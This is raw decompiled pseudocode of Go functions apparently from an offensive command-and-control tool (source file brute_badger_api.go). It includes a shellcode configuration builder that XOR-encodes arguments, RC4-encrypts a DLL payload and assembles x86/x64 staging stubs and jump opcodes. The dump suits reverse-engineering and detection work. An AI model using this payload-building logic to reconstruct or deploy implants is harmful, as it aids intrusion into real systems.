  _QWORD *v128; // [rsp+F4h] [rbp-10h]
  __int64 v129; // [rsp+12Ch] [rbp+28h]
  __int64 v130; // [rsp+12Ch] [rbp+28h]
  __int64 v131; // [rsp+134h] [rbp+30h]
  __int64 v132; // [rsp+134h] [rbp+30h]
  __int64 v133; // [rsp+13Ch] [rbp+38h]
  __int64 v134; // [rsp+13Ch] [rbp+38h]
  unsigned __int64 v135; // [rsp+144h] [rbp+40h]
  unsigned __int64 v136; // [rsp+144h] [rbp+40h]
  int v137; // [rsp+14Ch] [rbp+48h]
  __int64 v138; // [rsp+14Ch] [rbp+48h]
  int v139; // [rsp+154h] [rbp+50h]
  __int64 v140; // [rsp+154h] [rbp+50h]
  __int64 v141; // [rsp+15Ch] [rbp+58h]
  __int64 v142; // [rsp+15Ch] [rbp+58h]
  unsigned __int64 v143; // [rsp+164h] [rbp+60h]
  unsigned __int64 v144; // [rsp+164h] [rbp+60h]
  _2__QWORDs v145; // 0:kr00_16.16
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v106 <= *(_QWORD *)(v13 + 16) )
  {
    v130 = a1;
    v132 = a2;
    v134 = a3;
    v136 = a4;
    v138 = a5;
    v140 = a6;
    v142 = a7;
    v144 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v130;
    a2 = v132;
    a3 = v134;
    a4 = v136;
    a5 = v138;
    a6 = v140;
    a7 = v142;
    a8 = v144;
  }
  v129 = a1;
  v131 = a2;
  v137 = a5;
  v139 = a6;
  v143 = a8;
  v135 = a4;
  v141 = a7;
  v133 = a3;
  v14 = (_QWORD *)runtime.makeslice(&RTYPE_uint8, 8, 8);
  *v14 = v129;
  if ( v131 <= 0 )
  {
    memset(v118, 0, sizeof(v118));
    v17 = 9;
    v22 = v118;
  }
  else
  {
    v128 = v14;
    v93 = 0;
    if ( v131 > 3 )
      v93 = v135;
    v15 = runtime.growslice(4, &RTYPE_uint8);
    *(_DWORD *)(v15 + 4) = v93;
    if ( v131 > 3 )
    {
      v119 = (_BYTE *)v15;
      v105 = v16;
      v18 = runtime.makeslice(&RTYPE_uint8, v135, v135);
      v127 = v18;
      v19 = v135;
      v20 = v133;
      for ( i = 0; (__int64)v19 > (__int64)i; i = v84 )
      {
        if ( *(unsigned __int8 *)(v20 + i) >= 0x80u )
        {
          v109 = i;
          v89 = runtime.decoderune(v20, v19, i)._1;
          v19 = v135;
          v85 = v135 <= v109;
          v20 = v133;
          v84 = v89;
          i = v109;
          v18 = v127;
        }
        else
        {
          v84 = i + 1;
          v85 = v19 <= i;
        }
        if ( v85 )
          runtime.panicIndex(i, i, v19);
        *(_BYTE *)(v18 + i) = v19 ^ *(_BYTE *)(v20 + i);
      }
      v86 = v19 + 8;
      if ( v105 < v19 + 8 )
      {
        v88 = runtime.growslice(v19, &RTYPE_uint8);
        v19 = v135;
        v87 = v88;
        v18 = v127;
      }
      else
      {
        v87 = (__int64)v119;
      }
      v104 = v86;
      v119 = (_BYTE *)v87;
      runtime.memmove(v87 + 8, v18, v19);
      v17 = v104;
      v15 = (__int64)v119;
    }
    else
    {
      if ( v16 < 9 )
        v15 = runtime.growslice(1, &RTYPE_uint8);
      *(_BYTE *)(v15 + 8) = 0;
      v17 = 9;
    }
    v22 = (_BYTE *)v15;
    v14 = v128;
  }
  v23 = v17 + 8;
  if ( v17 >= 0xFFFFFFFFFFFFFFF8LL || v17 == 0 )
  {
    v24 = 8;
  }
  else
  {
    v104 = v17;
    v119 = v22;
    v14 = (_QWORD *)runtime.growslice(v17, &RTYPE_uint8);
    v22 = v119;
    v24 = v25;
    v17 = v104;
  }
  v114 = v24;
  v113 = v23;
  v123 = v14;
  runtime.memmove(v14 + 1, v22, v17);
  v26 = v113;
  v27 = v113 + 4;
  v28 = v114;
  if ( v114 < v113 + 4 )
  {
    v29 = runtime.growslice(4, &RTYPE_uint8);
    v27 = v30;
    v26 = v113;
  }
  else
  {
    v29 = (__int64)v123;
  }
  *(_DWORD *)(v29 + v26) = v137;
  v31 = v27 + 4;
  v97 = v139;
  if ( v28 < v27 + 4 )
  {
    v113 = v27;
    v29 = runtime.growslice(4, &RTYPE_uint8);
    v27 = v113;
  }
  v113 = v31;
  *(_DWORD *)(v29 + v27) = v97;
  if ( v143 != 0 )
  {
    v117 = v28;
    v126 = v29;
    v96 = v143;
    v34 = runtime.makeslice(&RTYPE_uint8, v143, v143);
    v128 = (_QWORD *)v34;
    v35 = v143;
    v36 = v141;
    for ( j = 0; (__int64)v35 > (__int64)j; j = v38 )
    {
      if ( *(unsigned __int8 *)(v36 + j) >= 0x80u )
      {
        v108 = j;
        v90 = runtime.decoderune(v36, v35, j)._1;
        v35 = v143;
        v39 = v143 <= v108;
        v36 = v141;
        v38 = v90;
        j = v108;
        v34 = (__int64)v128;
      }
      else
      {
        v38 = j + 1;
        v39 = v35 <= j;
      }
      if ( v39 )
        runtime.panicIndex(j, j, v35);
      *(_BYTE *)(v34 + j) = v35 ^ *(_BYTE *)(v36 + j);
    }
    v40 = v35 + 4;
    if ( v35 >= 0xFFFFFFFFFFFFFFFCLL || v35 == 0 )
    {
      v41 = &v96;
    }
    else
    {
      v42 = runtime.growslice(v35, &RTYPE_uint8);
      v35 = v143;
      v41 = (int *)v42;
      v34 = (__int64)v128;
    }
    v112 = v40;
    v122 = v41;
    runtime.memmove(v41 + 1, v34, v35);
    v29 = v126;
    v28 = v117;
    v31 = v113;
    v32 = v112;
    v33 = v122;
  }
  else
  {
    v102 = 0;
    v103 = 0;
    v32 = 5;
    v33 = &v102;
  }
  v43 = v32 + v31;
  if ( v28 < v32 + v31 )
  {
    v115 = v32;
    v124 = v33;
    v29 = runtime.growslice(v32, &RTYPE_uint8);
    v32 = v115;
    v33 = v124;
    v43 = v44;
    v31 = v113;
  }
  v114 = v28;
  v113 = v43;
  v123 = (_QWORD *)v29;
  runtime.memmove(v29 + v31, v33, v32);
  if ( a11 != 0 )
  {
    v95 = a11;
    v47 = runtime.makeslice(&RTYPE_uint8, a11, a11);
    v128 = (_QWORD *)v47;
    v48 = a11;
    v49 = a10;
    for ( k = 0; (__int64)v48 > k; k = v51 )
    {
      if ( *(unsigned __int8 *)(v49 + k) >= 0x80u )
      {
        v107 = k;
        v91 = runtime.decoderune(v49, v48, k)._1;
        v48 = a11;
        v52 = a11 <= v107;
        v49 = a10;
        v51 = v91;
        k = v107;
        v47 = (__int64)v128;
      }
      else
      {
        v51 = k + 1;
        v52 = v48 <= k;
      }
      if ( v52 )
        runtime.panicIndex(k, k, v48);
      *(_BYTE *)(v47 + k) = v48 ^ *(_BYTE *)(v49 + k);
    }
    v53 = v48 + 4;
    if ( v48 >= 0xFFFFFFFFFFFFFFFCLL || v48 == 0 )
    {
      v54 = &v95;
    }
    else
    {
      v55 = runtime.growslice(v48, &RTYPE_uint8);
      v48 = a11;
      v54 = (int *)v55;
      v47 = (__int64)v128;
    }
    v111 = v53;
    v121 = v54;
    runtime.memmove(v54 + 1, v47, v48);
    v45 = v111;
    v46 = v121;
  }
  else
  {
    v100 = 0;
    v101 = 0;
    v45 = 5;
    v46 = &v100;
  }
  v56 = v113;
  v57 = v45 + v113;
  v58 = v114;
  if ( v114 < v45 + v113 )
  {
    v124 = v46;
    v115 = v45;
    v60 = runtime.growslice(v45, &RTYPE_uint8);
    v56 = v113;
    v59 = v60;
    v58 = v61;
    v45 = v115;
    v46 = v124;
  }
  else
  {
    v59 = (__int64)v123;
  }
  v114 = v58;
  v113 = v57;
  v123 = (_QWORD *)v59;
  runtime.memmove(v59 + v56, v46, v45);
  if ( a13 != 0 )
  {
    if ( (unsigned __int8)runtime.memequal(a13 + a12 - 1, &unk_90EFE0, 1) != 0 )
    {
      v62 = a13;
      v63 = a12;
    }
    else
    {
      v145 = runtime.concatstring2(0, a12, a13, &unk_90EFE0, 1);
      v63 = v145._0;
      v62 = v145._1;
    }
  }
  else
  {
    v62 = 0;
    v63 = a12;
  }
  if ( v62 != 0 )
  {
    v116 = v62;
    v125 = v63;
    v94 = v62;
    v64 = runtime.makeslice(&RTYPE_uint8, v62, v62);
    v128 = (_QWORD *)v64;
    v65 = v116;
    v66 = v125;
    for ( m = 0; (__int64)m < (__int64)v65; m = v79 )
    {
      if ( *(unsigned __int8 *)(m + v66) >= 0x80u )
      {
        v106 = m;
        v92 = runtime.decoderune(v66, v65, m)._1;
        v65 = v116;
        v80 = v106 < v116;
        v66 = v125;
        v79 = v92;
        m = v106;
        v64 = (__int64)v128;
      }
      else
      {
        v79 = m + 1;
        v80 = m < v65;
      }
      if ( !v80 )
        runtime.panicIndex(m, m, v65);
      *(_BYTE *)(v64 + m) = v65 ^ *(_BYTE *)(m + v66);
    }
    v81 = v65 + 4;
    if ( v65 >= 0xFFFFFFFFFFFFFFFCLL || v65 == 0 )
    {
      v82 = &v94;
    }
    else
    {
      v83 = runtime.growslice(v65, &RTYPE_uint8);
      v65 = v116;
      v82 = (int *)v83;
      v64 = (__int64)v128;
    }
    v110 = v81;
    v120 = v82;
    runtime.memmove(v82 + 1, v64, v65);
    v68 = v110;
    v69 = v120;
  }
  else
  {
    v98 = 0;
    v99 = 0;
    v68 = 5;
    v69 = &v98;
  }
  v70 = v113;
  v71 = v68 + v113;
  v72 = v114;
  if ( v114 < v68 + v113 )
  {
    v115 = v68;
    v124 = v69;
    v74 = runtime.growslice(v68, &RTYPE_uint8);
    v70 = v113;
    v73 = v74;
    v72 = v75;
    v68 = v115;
    v69 = v124;
  }
  else
  {
    v73 = (__int64)v123;
  }
  v113 = v71;
  v114 = v72;
  v123 = (_QWORD *)v73;
  runtime.memmove(v73 + v70, v69, v68);
  result._0 = v123;
  result._1 = v113;
  result._2 = v114;
  return result;
}


/* ---- main.shc_config_builder  @ ./brute_badger_api.go:2521  ---- */
// main.shc_config_builder
_8__QWORDs __golang main.shc_config_builder(
        void *a1,
        __int64 a2,
        unsigned __int8 a3,
        __int64 a4,
        __int64 a5,
        unsigned __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9)
{
  __int64 v9; // r14
  void *v10; // rsi
  bool v11; // zf
  __int64 v12; // r11
  char *v13; // rcx
  __int64 v14; // rbx
  bool v15; // zf
  _BYTE *v16; // rax
  __int64 v17; // rbx
  __int64 v18; // rdx
  unsigned __int64 v19; // rcx
  __int64 v20; // rbx
  __int64 v21; // rdx
  __int64 v22; // rdi
  __int64 v23; // rbx
  unsigned __int64 v24; // rcx
  __int64 v25; // rax
  __int64 v26; // rax
  __int64 v27; // rdx
  __int64 v28; // rcx
  __int64 v29; // rbx
  unsigned __int64 v30; // rsi
  __int64 v31; // rcx
  __int64 v32; // rdx
  _QWORD *v39; // rax
  __int64 v40; // rax
  unsigned __int64 v41; // rcx
  signed __int64 v42; // rdx
  __int64 v43; // rdi
  signed __int64 v44; // rbx
  uint8 *v45; // rax
  __int64 v46; // rdi
  __int64 v47; // rdx
  __int64 v48; // rbx
  _QWORD *v49; // rax
  __int64 v50; // rax
  unsigned __int64 v51; // rcx
  signed __int64 v52; // rdx
  __int64 v53; // rdi
  signed __int64 v54; // rbx
  uint8 *v55; // rax
  __int64 v56; // rdi
  __int64 v57; // rdx
  __int64 v58; // rbx
  unsigned __int64 v59; // rdi
  __int64 v60; // rax
  __int64 v61; // rax
  uint8 *v62; // rcx
  void **v63; // r11
  __int64 v64; // rbx
  __int64 v65; // rcx
  __int64 v66; // rdi
  __int64 v67; // rax
  __int64 v68; // rbx
  __int64 v69; // rax
  unsigned __int64 v70; // rcx
  __int64 v71; // rax
  __int64 v72; // rbx
  __int64 v75; // rax
  __int64 v76; // rbx
  __int64 v77; // rcx
  __int64 v78; // rax
  __int64 v79; // rbx
  __int64 v80; // rax
  __int64 v81; // rbx
  __int64 v82; // rcx
  _QWORD v83[24]; // [rsp+20h] [rbp-2D8h] BYREF
  unsigned __int8 v84; // [rsp+E7h] [rbp-211h]
  __int64 v85; // [rsp+E8h] [rbp-210h]
  __int64 v86; // [rsp+F0h] [rbp-208h]
  __int64 v87; // [rsp+F8h] [rbp-200h]
  unsigned __int64 v88; // [rsp+100h] [rbp-1F8h]
  __int64 v89; // [rsp+108h] [rbp-1F0h]
  __int64 v90; // [rsp+110h] [rbp-1E8h]
  unsigned __int64 v91; // [rsp+118h] [rbp-1E0h]
  signed __int64 v92; // [rsp+120h] [rbp-1D8h]
  signed __int64 v93; // [rsp+128h] [rbp-1D0h]
  unsigned __int64 v94; // [rsp+130h] [rbp-1C8h]
  unsigned __int64 v95; // [rsp+138h] [rbp-1C0h]
  __int64 v96; // [rsp+140h] [rbp-1B8h]
  __int64 v97; // [rsp+148h] [rbp-1B0h]
  __int64 v98; // [rsp+150h] [rbp-1A8h]
  __int64 v99; // [rsp+158h] [rbp-1A0h]
  __int64 v100; // [rsp+160h] [rbp-198h]
  __int64 v101; // [rsp+168h] [rbp-190h]
  unsigned __int64 v102; // [rsp+170h] [rbp-188h]
  __int64 v103; // [rsp+178h] [rbp-180h]
  __int64 v104; // [rsp+180h] [rbp-178h]
  unsigned __int64 v105; // [rsp+188h] [rbp-170h]
  __int64 v106; // [rsp+190h] [rbp-168h]
  __int64 v107; // [rsp+198h] [rbp-160h]
  __int64 v108; // [rsp+1A0h] [rbp-158h]
  __int64 v109; // [rsp+1A8h] [rbp-150h]
  __int64 v110; // [rsp+1B0h] [rbp-148h]
  __int64 v111; // [rsp+1B8h] [rbp-140h]
  __int64 v112; // [rsp+1C0h] [rbp-138h]
  __int64 v113; // [rsp+1C8h] [rbp-130h]
  __int64 v114; // [rsp+1D0h] [rbp-128h]
  __int64 v115; // [rsp+1D8h] [rbp-120h]
  __int64 v116; // [rsp+1E0h] [rbp-118h]
  char v117[32]; // [rsp+1E8h] [rbp-110h] BYREF
  char v118[32]; // [rsp+208h] [rbp-F0h] BYREF
  __int64 v119; // [rsp+228h] [rbp-D0h]
  __int64 v120; // [rsp+230h] [rbp-C8h]
  __int64 v121; // [rsp+238h] [rbp-C0h]
  __int64 v122; // [rsp+240h] [rbp-B8h]
  __int64 v123; // [rsp+248h] [rbp-B0h]
  uint8 *v124; // [rsp+250h] [rbp-A8h]
  uint8 *v125; // [rsp+258h] [rbp-A0h]
  __int64 v126; // [rsp+260h] [rbp-98h]
  __int64 v127; // [rsp+268h] [rbp-90h]
  __int64 v128; // [rsp+270h] [rbp-88h]
  __int64 v129; // [rsp+278h] [rbp-80h]
  char *v130; // [rsp+280h] [rbp-78h]
  __int64 v131; // [rsp+288h] [rbp-70h]
  __int64 v132; // [rsp+290h] [rbp-68h]
  __int64 v133; // [rsp+298h] [rbp-60h]
  __int64 v134; // [rsp+2A0h] [rbp-58h]
  __int64 v135; // [rsp+2A8h] [rbp-50h]
  __int64 v136; // [rsp+2B0h] [rbp-48h]
  _BYTE *v137; // [rsp+2B8h] [rbp-40h]
  uint8 *v138; // [rsp+2C0h] [rbp-38h]
  __int64 v139; // [rsp+2C8h] [rbp-30h]
  __int128 v140; // [rsp+2D0h] [rbp-28h] BYREF
  __int128 v141; // [rsp+2E0h] [rbp-18h]
  void *v142; // [rsp+300h] [rbp+8h]
  void *v143; // [rsp+300h] [rbp+8h]
  __int64 v144; // [rsp+308h] [rbp+10h]
  __int64 v145; // [rsp+308h] [rbp+10h]
  unsigned __int8 v146; // [rsp+310h] [rbp+18h]
  __int64 v147; // [rsp+318h] [rbp+20h]
  __int64 v148; // [rsp+318h] [rbp+20h]
  __int64 v149; // [rsp+320h] [rbp+28h]
  __int64 v150; // [rsp+320h] [rbp+28h]
  unsigned __int64 v151; // [rsp+328h] [rbp+30h]
  unsigned __int64 v152; // [rsp+328h] [rbp+30h]
  __int64 v153; // [rsp+330h] [rbp+38h]
  __int64 v154; // [rsp+338h] [rbp+40h]
  __int64 v155; // [rsp+338h] [rbp+40h]
  __int64 v156; // [rsp+340h] [rbp+48h]
  `struct { F uintptr; .autotmp_64 string }` *`p_struct { F uintptr; .autotmp_64 string }`; // 0:rax.8
  _2__QWORDs v158; // 0:kr140_16.16
  _2__QWORDs jmp_opcode; // 0:kr200_16.16
  _2__QWORDs v160; // 0:kr210_16.16
  _2__QWORDs v161; // 0:kr220_16.16
  _2__QWORDs v162; // 0:kr260_16.16
  _2__QWORDs v163; // 0:kr270_16.16
  _2__QWORDs v164; // 0:kr320_16.16
  _2__QWORDs v165; // 0:kr330_16.16
  _3__QWORDs v166; // 0:kr20_24.24
  _3__QWORDs v167; // 0:kr48_24.24
  _3__QWORDs v168; // 0:kr120_24.24
  _3__QWORDs v169; // 0:kr1A8_24.24
  _3__QWORDs v170; // 0:kr1C0_24.24
  _3__QWORDs v171; // 0:kr1E8_24.24
  _3__QWORDs v172; // 0:kr240_24.24
  _3__QWORDs v173; // 0:kr280_24.24
  _8__QWORDs__DWORD v174; // 0:kr150_72.72
  _8__QWORDs__DWORD v175; // 0:kr2D8_72.72
  _9__QWORDs__QWORD_x15 v176; // 0:kr60_192.192
  _8__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8,24:rdi.40

  while ( (unsigned __int64)&v83[12] <= *(_QWORD *)(v9 + 16) )
  {
    v143 = a1;
    v145 = a2;
    v146 = a3;
    v148 = a4;
    v150 = a5;
    v152 = a6;
    v153 = a7;
    v155 = a8;
    v156 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v143;
    a2 = v145;
    a3 = v146;
    a4 = v148;
    a5 = v150;
    a6 = v152;
    a7 = v153;
    a8 = v155;
    a9 = v156;
  }
  v154 = a8;
  v151 = a6;
  v116 = a7;
  v115 = a9;
  v144 = a2;
  v149 = a5;
  v84 = a3;
  v142 = a1;
  v147 = a4;
  main.GenRandomBytes(8);
  v166 = runtime.stringtoslicebyte(0);
  v127 = v166._0;
  v97 = v166._1;
  v98 = v166._2;
  main.GenRandomBytes(8);
  v167 = runtime.stringtoslicebyte(v118);
  v96 = v167._1;
  v126 = v167._0;
  v10 = &unk_84C120;
  if ( v154 == 0 )
    v10 = &unk_84C11D;
  v176 = main.payload_arg_builder(
           v142,
           v144,
           (__int64)v10,
           3,
           v167._0,
           v167._1,
           v167._2,
           v84,
           v116,
           v147,
           v149,
           v151,
           v115);
  v64 = v176._1;
  v65 = v176._2;
  v66 = v176._3;
  qmemcpy(v83, v176._9, 120);
  v85 = v176._7;
  v119 = v176._6;
  v112 = v176._5;
  v136 = v176._4;
  v131 = v176._9[3];
  v89 = v176._9[1];
  v121 = v176._9[0];
  v87 = v176._9[8];
  if ( LOBYTE(v176._0) != 0 )
  {
    v103 = v176._8;
    v86 = v83[7];
    v91 = v83[12];
    v120 = v83[9];
    v122 = v83[13];
    v105 = v83[4];
    v88 = v83[10];
    v123 = v83[11];
    v90 = v83[14];
    v104 = v83[2];
    if ( v83[2] > 0LL )
    {
      v100 = v176._3;
      v128 = v176._1;
      v99 = v176._2;
      v168 = runtime.stringtoslicebyte(0);
      v11 = v154 == 0;
      v66 = v100;
      v97 = v168._1;
      v127 = v168._0;
      v98 = v168._2;
      v65 = v99;
      v64 = v128;
    }
    else
    {
      v11 = v154 == 0;
    }
    if ( v11 )
    {
      v158 = main.bytes_to_opcode86(v64, v65, v66, 1);
      v67 = v158._0;
      v68 = v158._1;
      v13 = "x86 ";
    }
    else
    {
      v174 = main.bytes_to_opcode64(v64, v65, v66, 1);
      v67 = v174._0;
      v68 = v174._1;
      LODWORD(v12) = v174._8;
      v13 = "x64 ";
    }
    v130 = v13;
    v106 = v68;
    v132 = v67;
    v169 = main.pack_staging_args(v103, v104, v131, v105, v86, v87, v120, v88, v12, v123, v91, v122, v90);
    v69 = v169._0;
    v70 = v169._2;
    if ( v89 != 0 )
    {
      v102 = v169._2;
      v101 = v169._1;
      v129 = v169._0;
      v170 = runtime.stringtoslicebyte(v117);
      v171 = main.rc4EncryptDllToBytes((uint8 *)v170._0, v170._1, v170._2, v127, v97, v98);
      v111 = v171._1;
      v135 = v171._0;
      v16 = (_BYTE *)runtime.growslice(1, &RTYPE_uint8);
      *v16 = v89;
      v17 = v111;
      v18 = v111 + 1;
      if ( v19 < v111 + 1 )
      {
        v16 = (_BYTE *)runtime.growslice(v111, &RTYPE_uint8);
        v18 = v20;
        v17 = v111;
      }
      v113 = v18;
      v137 = v16;
      runtime.memmove(v16 + 1, v135, v17);
      v21 = v101;
      v22 = v113;
      v23 = v113 + v101;
      v24 = v102;
      if ( v102 < v113 + v101 )
      {
        v25 = runtime.growslice(v113, &RTYPE_uint8);
        v21 = v101;
        v22 = v113;
      }
      else
      {
        v25 = v129;
      }
      v102 = v24;
      v101 = v23;
      v129 = v25;
      runtime.memmove(v25 + v21, v137, v22);
      v15 = v154 == 0;
      v70 = v102;
      v14 = v101;
      v69 = v129;
    }
    else
    {
      v14 = v169._1 + 1LL;
      if ( v169._2 < (unsigned __int64)(v169._1 + 1LL) )
        v69 = runtime.growslice(1, &RTYPE_uint8);
      v15 = v154 == 0;
      *(_BYTE *)(v14 + v69 - 1) = 0;
    }
    if ( v15 )
    {
      jmp_opcode = main.get_jmp_opcode(v69, v14, v70, 1);
      v71 = jmp_opcode._0;
      v72 = jmp_opcode._1;
    }
    else
    {
      v160 = main.get_jmp_opcode(v69, v14, v70, 0);
      v71 = v160._0;
      v72 = v160._1;
    }
    v89 = v72;
    v121 = v71;
    if ( v103 <= 0 )
    {
      v31 = v127;
      v32 = v98;
    }
    else
    {
      v114 = v103;
      v26 = runtime.makeslice(&RTYPE_uint8, v97, v97);
      v27 = v127;
      v28 = v97;
      v29 = 0;
      v30 = 0;
      while ( v28 > v29 )
      {
        if ( v30 >= 8 )
          runtime.panicIndex(v30, v29, 8);
        *(_BYTE *)(v26 + v29) = *((_BYTE *)&v114 + v30) ^ *(_BYTE *)(v27 + v29);
        v59 = v30 + 1;
        if ( v30 == 3 )
          v59 = 0;
        ++v29;
        v30 = v59;
      }
      v139 = v26;
      v140 = 0;
      v141 = 0;
      v60 = runtime.convTslice(v27, v28, v98);
      *(_QWORD *)&v140 = &`RTYPE_[]uint8`;
      *((_QWORD *)&v140 + 1) = v60;
      v61 = runtime.convTslice(v139, v97, v97);
      *(_QWORD *)&v141 = &`RTYPE_[]uint8`;
      *((_QWORD *)&v141 + 1) = v61;
      v165 = fmt.Sprintf("Encryption key (%X => %X)", 25, &v140, 2, 2);
      v116 = v165._1;
      v138 = (uint8 *)v165._0;
      `p_struct { F uintptr; .autotmp_64 string }` = (`struct { F uintptr; .autotmp_64 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_64 string }`);
      `p_struct { F uintptr; .autotmp_64 string }`->.F = (uintptr)main.shc_config_builder.func1;
      `p_struct { F uintptr; .autotmp_64 string }`->.autotmp_64.len = v116;
      if ( dword_B89DB0 != 0 )
      {
        v63 = runtime.gcWriteBarrier1();
        v62 = v138;
        *v63 = v138;
      }
      else
      {
        v62 = v138;
      }
      `p_struct { F uintptr; .autotmp_64 string }`->.autotmp_64.str = v62;
      runtime.newproc(`p_struct { F uintptr; .autotmp_64 string }`);
      v31 = v139;
      v32 = v97;
    }
    v98 = v32;
    v127 = v31;
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, v119, v85)._1 != 0 )
    {
      if ( v154 != 0 )
      {
        v49 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, v119, v85);
        v50 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v49, &unk_84C120, 3);
        v51 = *(_QWORD *)(v50 + 16);
        v52 = *(_QWORD *)(v50 + 8);
        v53 = v96;
        v54 = v52 + v96;
        v55 = *(uint8 **)v50;
        if ( v51 < v52 + v96 )
        {
          v92 = v52;
          v55 = (uint8 *)runtime.growslice(v96, &RTYPE_uint8);
          v52 = v92;
          v53 = v96;
        }
        v124 = v55;
        v92 = v54;
        v94 = v51;
        runtime.memmove(&v55[v52], v126, v53);
        v173 = main.rc4EncryptDllToBytes(v124, v92, v94, v127, v97, v98);
        v80 = v173._0;
        v81 = v173._1;
        v82 = v173._2;
        if ( v104 == 0 )
        {
          v56 = v97;
          v57 = v97 + v173._1;
          if ( v173._2 < (unsigned __int64)(v97 + v173._1) )
          {
            v107 = v173._1;
            v80 = runtime.growslice(v97, &RTYPE_uint8);
            v56 = v97;
            v57 = v58;
            v81 = v107;
          }
          v133 = v80;
          v107 = v57;
          v109 = v82;
          runtime.memmove(v80 + v81, v127, v56);
          v82 = v109;
          v81 = v107;
          v80 = v133;
        }
        v175 = main.bytes_to_opcode64(v80, v81, v82, 0);
        v164 = runtime.concatstring2(0, v132, v106, v175._0, v175._1);
        v78 = v164._0;
        v79 = v164._1;
      }
      else
      {
        v39 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, v119, v85);
        v40 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v39, &unk_84C11D, 3);
        v41 = *(_QWORD *)(v40 + 16);
        v42 = *(_QWORD *)(v40 + 8);
        v43 = v96;
        v44 = v42 + v96;
        v45 = *(uint8 **)v40;
        if ( v41 < v42 + v96 )
        {
          v93 = v42;
          v45 = (uint8 *)runtime.growslice(v96, &RTYPE_uint8);
          v42 = v93;
          v43 = v96;
        }
        v93 = v44;
        v95 = v41;
        v125 = v45;
        runtime.memmove(&v45[v42], v126, v43);
        v172 = main.rc4EncryptDllToBytes(v125, v93, v95, v127, v97, v98);
        v75 = v172._0;
        v76 = v172._1;
        v77 = v172._2;
        if ( v104 == 0 )
        {
          v46 = v97;
          v47 = v97 + v172._1;
          if ( v172._2 < (unsigned __int64)(v97 + v172._1) )
          {
            v108 = v172._1;
            v75 = runtime.growslice(v97, &RTYPE_uint8);
            v46 = v97;
            v47 = v48;
            v76 = v108;
          }
          v110 = v77;
          v108 = v47;
          v134 = v75;
          runtime.memmove(v75 + v76, v127, v46);
          v77 = v110;
          v76 = v108;
          v75 = v134;
        }
        v162 = main.bytes_to_opcode86(v75, v76, v77, 0);
        v163 = runtime.concatstring2(0, v132, v106, v162._0, v162._1);
        v78 = v163._0;
        v79 = v163._1;
      }
    }
    else
    {
      v79 = v106;
      v78 = v132;
    }
    result._2 = v136;
    result._3 = v112;
    result._4 = v121;
    result._5 = v89;
    result._6 = v78;
    result._7 = v79;
    result._0 = v130;
    result._1 = 4;
  }
  else
  {
    v161 = runtime.slicebytetostring(0, v176._1, v176._2);
    result._0 = v161._0;
    result._1 = v161._1;
    result._2 = 0;
    result._3 = 0;
    result._4 = 0;
    result._5 = 0;
    result._6 = 0;
    result._7 = 0;
  }
  return result;
}


/* ---- main.shc_config_builder.func1  @ ./brute_badger_api.go:2573  ---- */

